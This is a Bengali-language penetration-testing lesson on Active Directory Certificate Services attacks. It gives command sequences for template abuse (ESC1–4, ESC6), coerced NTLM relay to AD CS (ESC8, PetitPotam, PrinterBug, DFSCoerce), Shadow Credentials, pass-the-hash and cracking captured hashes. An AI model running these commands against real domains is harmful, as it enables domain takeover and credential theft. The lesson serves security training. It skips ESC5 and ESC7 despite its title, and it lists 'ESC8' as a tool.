# ক্লাস ১৬: Active Directory ADCS ESC1-8 — Tier-0 Compromise 🏰

> **লেভেল:** God-Mode | **পূর্বশর্ত:** AD basics, Kerberos, BloodHound

---

## 🎯 এই ক্লাসে যা শিখব

- ADCS (Active Directory Certificate Services) architecture
- ESC1 through ESC8 vulnerabilities
- Certificate-based authentication attacks
- Shadow Credentials (msDS-KeyCredentialLink)
- Coerced Authentication attacks (PrinterBug, PetitPotam, DFSCoerce)
- NTLM Relay এর সাথে ADCS combination

---

## 🔐 ADCS Architecture

```
Certificate Authority (CA) হলো AD-এর PKI backbone।

Root CA → Intermediate CA → Issue Certificates
                               ↓
                     - User authentication
                     - Computer authentication
                     - Code signing
                     - Smart card login

Certificate Templates → কে কোন cert নিতে পারবে define করে
```

---

## 🔴 ESC1: Template Misconfiguration

```bash
# ESC1: Low-priv user যদি subject alternative name (SAN) specify করতে পারে
#         → যেকোনো user হিসেবে cert নিন → Domain Admin attack!

# 1. Vulnerable templates খুঁজুন
Certify.exe find /vulnerable

# বা certipy (Python)
certipy find -u john@corp.local -p Password1 -dc-ip 10.0.0.1

# ESC1 output:
# Template: VulnerableTemplate
# msPKI-Certificate-Name-Flag: ENROLLEE_SUPPLIES_SUBJECT
# pkiextendedkeyusage: Client Authentication
# Permissions: Domain Users can Enroll

# 2. Domain Admin হিসেবে cert request করুন
certipy req -u john@corp.local -p Password1 \
    -ca CORP-CA \
    -template VulnerableTemplate \
    -upn administrator@corp.local \
    -dc-ip 10.0.0.1

# 3. Certificate দিয়ে authenticate করুন
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.1
# → NTLM hash + TGT পাবেন

# 4. Pass-the-Hash
secretsdump.py -hashes ':NTLMhash' administrator@10.0.0.1
```

---

## 🔴 ESC2: Any Purpose Template

```bash
# Any Purpose EKU → code signing, auth, etc. সবই করা যায়

certipy find -u john@corp.local -p Password1 -dc-ip 10.0.0.1 -stdout | \
    grep -A 20 "ESC2"

certipy req -u john@corp.local -p Password1 \
    -ca CORP-CA \
    -template AnyPurposeTemplate \
    -dc-ip 10.0.0.1
```

---

## 🔴 ESC3: Enrollment Agent Template

```bash
# Enrollment Agent দিয়ে অন্যদের হয়ে cert apply করা

# Step 1: EA certificate নিন
certipy req -u john@corp.local -p Password1 \
    -ca CORP-CA -template EnrollmentAgentTemplate

# Step 2: EA cert ব্যবহার করে admin cert নিন
certipy req -u john@corp.local -p Password1 \
    -ca CORP-CA -template User \
    -on-behalf-of corp\\administrator \
    -pfx john_ea.pfx
```

---

## 🔴 ESC4: Template Access Control

```bash
# Low-priv user কে template write permission আছে → template modify করুন → ESC1 বানান

# Certify.exe দিয়ে template ব্যবহার করুন:
Certify.exe template /template:"VulnerableACLTemplate" /value:"mspki-certificate-name-flag" /set:1

# certipy:
certipy template -u john@corp.local -p Password1 \
    -template VulnerableACLTemplate \
    -save-old \
    -dc-ip 10.0.0.1
# এখন ESC1 attack করুন
```

---

## 🔴 ESC6: EDITF_ATTRIBUTESUBJECTALTNAME2

```bash
# CA-level flag → যেকোনো request-এ SAN add করা যায়

# Check করুন
certutil -config "DC01\CORP-CA" -getreg "Policy\EditFlags"
# যদি EDITF_ATTRIBUTESUBJECTALTNAME2 থাকে → vulnerable

certipy req -u john@corp.local -p Password1 \
    -ca CORP-CA \
    -template User \
    -upn administrator@corp.local \
    -dc-ip 10.0.0.1
```

---

## 🔴 ESC8: NTLM Relay to AD CS HTTP

```bash
# HTTP endpoint → NTLM auth relay করুন → cert issue করান

# 1. PetitPotam দিয়ে DC coerce করুন (NTLM trigger)
python3 PetitPotam.py -u john -p Password123 -d corp.local \
    192.168.1.50 10.0.0.1
# DC (10.0.0.1) → আমাদের machine (192.168.1.50)-এ NTLM auth করবে!

# 2. impacket ntlmrelayx দিয়ে ADCS relay করুন
ntlmrelayx.py -t http://ADCS-SERVER/certsrv/certfnsh.asp \
    --adcs --template DomainController -smb2support

# 3. DC-এর certificate পাবেন → authenticate করুন
certipy auth -pfx dc01.pfx -dc-ip 10.0.0.1
# → DC NTLM hash!
```

---

## 🔑 Shadow Credentials

```bash
# msDS-KeyCredentialLink attribute manipulate করুন
# → Password ছাড়াই authenticate করুন (Certificate-based)

# Whisker দিয়ে attack
Whisker.exe add /target:targetuser

# certipy দিয়ে
certipy shadow auto -u john@corp.local -p Password1 \
    -account administrator -dc-ip 10.0.0.1

# → Administrator hash পাবেন!
```

---

## 🔄 Coerced Authentication

```bash
# DC-কে force করুন আমাদের কাছে authenticate করতে

# PrinterBug (SpoolSample)
SpoolSample.exe DC01.corp.local 192.168.1.50

# PetitPotam (MS-EFSRPC)
python3 PetitPotam.py ATTACKER_IP DC01.corp.local

# DFSCoerce
python3 dfscoerce.py -u john -p Password1 ATTACKER DC01

# Combine with Responder or ntlmrelayx
sudo Responder.py -I eth0 -wPv
# বা ntlmrelayx relay করুন

# Responder থেকে NTLMv2 hash → hashcat crack করুন
hashcat -m 5600 'DC01$::CORP:...' /usr/share/wordlists/rockyou.txt
```

---

## 🛠️ ADCS Attack Tools

| Tool            | ব্যবহার                      |
| --------------- | ---------------------------- |
| **Certify**     | Windows-based ADCS auditor   |
| **certipy**     | Python ADCS attack framework |
| **Whisker**     | Shadow Credentials           |
| **PetitPotam**  | NTLM coercion                |
| **ESC8**        | HTTP relay tool              |
| **PassTheCert** | Certificate authentication   |

---

## ✅ চেকলিস্ট

- [ ] ADCS architecture বুঝেছি
- [ ] certipy দিয়ে vulnerable templates খুঁজেছি
- [ ] ESC1 attack successfully করেছি
- [ ] ESC8 + PetitPotam relay করেছি
- [ ] Shadow Credentials attack বুঝেছি
- [ ] Certificate দিয়ে administrator authenticate করেছি
- [ ] BloodHound-এ ADCS paths দেখেছি
